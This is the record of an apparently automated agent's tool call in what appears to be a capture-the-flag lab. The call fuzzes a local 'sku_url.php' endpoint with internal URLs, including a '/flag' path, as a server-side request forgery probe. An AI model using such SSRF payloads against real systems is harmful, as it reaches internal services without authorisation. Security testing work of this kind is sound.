# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"url":"{{params(u)}}"},"fuzztag":true,"identifier":"","max-requests":8,"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"u":["http://127.0.0.1:4455/sku_transfer?sku=TRF123","http://127.0.0.1:4455/sku_transfer?sku=TRF456","http://127.0.0.1:4455/sku_search","http://127.0.0.1:4455/articles","http://127.0.0.1:4455/flag","http://127.0.0.1:4455/sku_process?data=test"]}},"identifier":"ssrf_probe_internal_paths"}
```

